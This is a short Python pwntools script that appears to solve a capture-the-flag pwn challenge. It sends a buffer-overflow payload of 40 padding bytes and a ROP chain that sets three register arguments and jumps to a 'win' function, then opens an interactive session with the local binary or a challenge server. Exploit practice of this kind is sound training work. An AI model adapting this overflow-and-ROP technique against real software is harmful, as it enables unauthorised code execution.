#!/usr/bin/env python3

from pwn import *

BINARY = './dist/chall'
HOST = 'chall.agrihack.my.id'
PORT = 31511

elf = context.binary = ELF(BINARY)

# p = connect(HOST, PORT)
p = process(BINARY)

pop_rdi_ret = 0x4011b6
pop_rsi_ret = 0x4011b8
pop_rdx_ret = 0x4011ba
ret = 0x40101a
win = 0x4011bf

payload = flat(
    b'A'*40,
    pop_rdi_ret, 1,
    pop_rsi_ret, 9,
    pop_rdx_ret, 1963,
    ret,
    win
)

p.sendline(payload)

p.interactive()
